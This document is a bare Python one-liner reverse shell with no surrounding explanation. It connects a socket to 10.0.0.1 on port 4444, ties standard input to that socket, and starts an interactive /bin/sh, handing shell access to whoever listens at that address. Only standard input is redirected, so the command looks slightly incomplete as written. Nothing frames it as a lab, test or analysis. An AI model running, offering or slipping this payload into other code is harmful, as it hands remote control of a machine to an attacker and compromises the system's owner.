import socket,subprocess,os;s=socket.socket();s.connect(("10.0.0.1",4444));os.dup2(s.fileno(),0);subprocess.call(["/bin/sh","-i"])
